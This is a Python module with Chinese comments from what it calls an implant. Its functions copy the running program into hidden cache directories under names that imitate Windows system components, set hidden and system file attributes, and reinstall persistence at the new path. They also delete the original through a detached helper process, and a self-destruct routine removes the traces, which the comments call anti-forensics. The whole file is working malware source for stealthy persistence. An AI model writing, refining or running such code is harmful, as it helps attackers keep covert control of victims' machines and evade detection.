# -*- coding: utf-8 -*-
"""植入体隐藏迁移 / 自毁（自 ops.py 拆出，1.0.7）。"""
import os
import random
import shutil
import subprocess
import sys
import threading

from .ops_common import (_IS_MAC, _IS_WIN, _PERSIST_MARKS, _load_marks, _mark, _run,
                         _self_paths)
from .ops_persist import persist
from .ops_lifecycle import persist_alive, unpersist


# ================================================================ 隐藏 ====
def hide_and_relocate(copy_dir=None):
    """把自身迁移到用户级隐藏目录，加 hidden+system 属性，并改写持久化指向。

    返回 (新路径, 说明列表)。
    """
    exe, script = _self_paths()
    if not script:
        return "", ["无法定位自身脚本"]

    notes = []
    if copy_dir:
        base = copy_dir
    elif _IS_WIN:
        base = os.path.join(os.environ.get("APPDATA") or os.path.expanduser("~"),
                            "Microsoft", "Windows", "Themes", "Caches")
    elif _IS_MAC:
        base = os.path.expanduser("~/Library/Caches/com.apple.dyld")
    else:
        base = os.path.expanduser("~/.cache/fontconfig")

    os.makedirs(base, exist_ok=True)

    # 已经在隐藏目录里：只补登记 + 重装持久化，不再复制一份。
    #
    # Linux 轨的 stub 启动时已把 zipapp 落到 ~/.cache/fontconfig/ 并用 execv
    # 接管，此刻 _self_paths() 返回的就是那个隐藏副本。再 copy 一份
    # dllhost_32.pyz 会让隐藏目录长期躺着两份同一个载荷，
    # 既浪费体积又是重复特征；对原文件安排延迟删除也会因文件被占用而失败。
    try:
        in_place = os.path.abspath(os.path.dirname(script)) == os.path.abspath(base)
    except Exception:
        in_place = False
    if in_place and os.path.exists(script):
        notes.append("已在隐藏目录内，跳过复制: %s" % script)
        if _IS_WIN:
            _run(["attrib", "+h", "+s", "+r", script])
            notes.append("已设置 hidden+system+readonly 属性")
        try:
            _ok, _bad = unpersist()
            notes.append("已清除旧持久化" if not _bad
                         else "旧持久化部分清除，残留: " + "; ".join(_bad))
        except Exception:
            pass
        _mark("hide", {"path": script})
        prev_self = os.environ.get("YJ_SELF")
        os.environ["YJ_SELF"] = script
        try:
            msg = persist("auto")
            notes.append("持久化已指向新路径: " + msg)
        except Exception as exc:
            # persist() 会把全部路径失败显式抛出。这里是 in_place 分支，
            # 隐藏副本就是当前执行的文件，不存在删了没救的情况，
            # 所以只记录失败不中断：此时属性已设、旧持久化已清，
            # 抛出去只会让机器停在更糟的中间状态。
            notes.append("持久化安装失败: %s（隐藏副本仍在，可手工拉起）" % exc)
        finally:
            if prev_self is None:
                os.environ.pop("YJ_SELF", None)
            else:
                os.environ["YJ_SELF"] = prev_self
        return script, notes

    # 伪装名：贴近系统组件命名习惯，后缀跟随自身形态（exe 必须是 .exe）
    is_exe = script.lower().endswith(".exe")
    pool = (["svchost_helper.exe", "winlogon_cache.exe", "dllhost_32.exe",
             "fontdrvhost.exe", "ctfmon_helper.exe"] if is_exe else
            ["svchost_helper.pyz", "winlogon_cache.pyz", "dllhost_32.pyz",
             "fontdrvhost.pyz", "ctfmon_helper.pyz"])
    dst = os.path.join(base, random.choice(pool))
    try:
        shutil.copy2(script, dst)
        notes.append("已复制到 %s" % dst)
    except Exception as exc:
        return script, ["复制失败: %s" % exc]

    if _IS_WIN:
        _run(["attrib", "+h", "+s", "+r", dst])
        _run(["attrib", "+h", "+s", base])
        notes.append("已设置 hidden+system+readonly 属性")
        # 给目录也加系统属性，资源管理器默认不显示
        _run(["attrib", "+h", "+s", os.path.dirname(base)])
        notes.append("父目录已隐藏")

    # 重写持久化，指向新位置
    try:
        _ok, _bad = unpersist()
        notes.append("已清除旧持久化" if not _bad
                     else "旧持久化部分清除，残留: " + "; ".join(_bad))
    except Exception:
        pass
    # persist 是否真的成功，直接决定下面能不能删原文件。
    #
    # 原实现无论 persist 成功与否都安排删除原文件：一旦 persist("auto")
    # 全部失败，40 秒后原文件被删而持久化一条没装上，进程还在内存里跑，
    # 重启后彻底失联，机器上也没有副本可救。
    # 现在只有确认至少一条持久化点真实落地，才允许删原文件。
    persisted = False
    try:
        # 关键顺序：先登记隐藏副本，再把 YJ_SELF 指向副本。
        # 若只改 sys.argv，_self_paths() 仍会优先读 YJ_SELF（此时原文件
        # 还在），持久化就被写成即将被删除的旧路径，重启后必然拉不起来。
        _mark("hide", {"path": dst})
        prev_self = os.environ.get("YJ_SELF")
        os.environ["YJ_SELF"] = dst
        try:
            msg = persist("auto")
        finally:
            if prev_self is None:
                os.environ.pop("YJ_SELF", None)
            else:
                os.environ["YJ_SELF"] = prev_self
        notes.append("持久化已指向新路径: " + msg)
        # 二次确认：不信 persist() 的返回值，直接去真实位置核对。
        # persist() 内部有多条分支，任何一条「返回了字符串但其实没装上」
        # 的历史包袱都会在这里被挡住。
        alive, _gone = persist_alive()
        persisted = bool(alive)
        if not persisted:
            notes.append("持久化落地核验失败，保留原文件以免重启失联")
    except Exception as exc:
        notes.append("重装持久化失败: %s（保留原文件）" % exc)

    # 原文件清理：只有在确认新副本 + 持久化都成立时才删。
    # 否则保留原文件，它至少还能被用户/计划任务手工拉起一次。
    if os.path.abspath(dst) != os.path.abspath(script):
        if persisted:
            _schedule_delete(script)
            notes.append("原文件已安排延迟删除")
        else:
            notes.append("持久化未确认，保留原文件: %s" % script)

    return dst, notes


_DEL_HELPER = (
    "import os,sys,time\n"
    "p=os.environ.get('YJ_DEL') or ''\n"
    "for _ in range(80):\n"
    "    try:\n"
    "        if p and os.path.exists(p):\n"
    "            os.remove(p)\n"
    "        if not (p and os.path.exists(p)):\n"
    "            break\n"
    "    except Exception:\n"
    "        pass\n"
    "    time.sleep(0.5)\n"
)


def _schedule_delete(path):
    """删除文件；若被自身进程占用，交给一个脱离的助手进程延时删除。

    早期实现用 `cmd /c "ping ... & del /f /q \\"path\\""`，在 Windows 上
    会因为 subprocess 的引号重写让 cmd 把整串当成带引号的单条命令，
    实测报「文件名、目录名或卷标语法不正确」，删除静默失败。
    改为：先清只读/隐藏/系统属性 -> 直接删 -> 失败则起独立 python
    助手进程轮询重试（路径走环境变量，彻底避开引号问题）。
    """
    if not path:
        return False
    path = os.path.abspath(path)
    if _IS_WIN:
        # 只读/系统属性会让 os.remove 抛 WinError 5
        _run(["attrib", "-r", "-h", "-s", path])
    try:
        os.remove(path)
        return True
    except Exception:
        pass

    env = dict(os.environ)
    env["YJ_DEL"] = path
    exe = sys.executable
    if _IS_WIN and exe.lower().endswith("python.exe"):
        alt = exe[:-10] + "pythonw.exe"
        if os.path.exists(alt):
            exe = alt
    kw = {}
    if _IS_WIN:
        # DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP：父进程退出后仍存活
        kw["creationflags"] = 0x00000008 | 0x00000200
    else:
        kw["start_new_session"] = True
    try:
        subprocess.Popen([exe, "-c", _DEL_HELPER], env=env,
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                         stdin=subprocess.DEVNULL, **kw)
        return True
    except Exception:
        return False


def self_destruct(remove_self=True):
    """完整自毁：清持久化 -> 删痕迹文件 -> 延迟删自身 -> 退出。

    顺序不能改：反取证/拆驻留的代码就在当前进程内存里，先删自身
    就再也没机会执行它们了。
    """
    report = []
    marks = _load_marks()
    try:
        _ok, _bad = unpersist()
        report.append("持久化: " + (", ".join(_ok) if _ok else "无"))
        if _bad:
            # 残留必须报出来，早期实现无论删成没删成功都返回「无痕迹」。
            # 操作员以为已经干净，实际上机器上还挂着自启动项。
            report.append("持久化残留(需手动处理): " + "; ".join(_bad))
    except Exception as exc:
        report.append("持久化清除失败: %s" % exc)

    # hide 之后进程可能跑在隐藏副本上、也可能还跑在原路径上，
    # 两条路径都要删干净。
    targets = []
    _, script = _self_paths()
    if script:
        targets.append(script)
    hp = (marks.get("hide") or {}).get("path")
    if hp and os.path.abspath(hp) not in [os.path.abspath(t) for t in targets]:
        targets.append(hp)

    if remove_self:
        for t in targets:
            if os.path.exists(t):
                _schedule_delete(t)
                report.append("已安排删除: " + t)

    # 清掉可能残留的临时文件
    for p in (_PERSIST_MARKS,):
        try:
            os.remove(p)
        except Exception:
            pass

    threading.Timer(0.8, lambda: os._exit(0)).start()
    return report
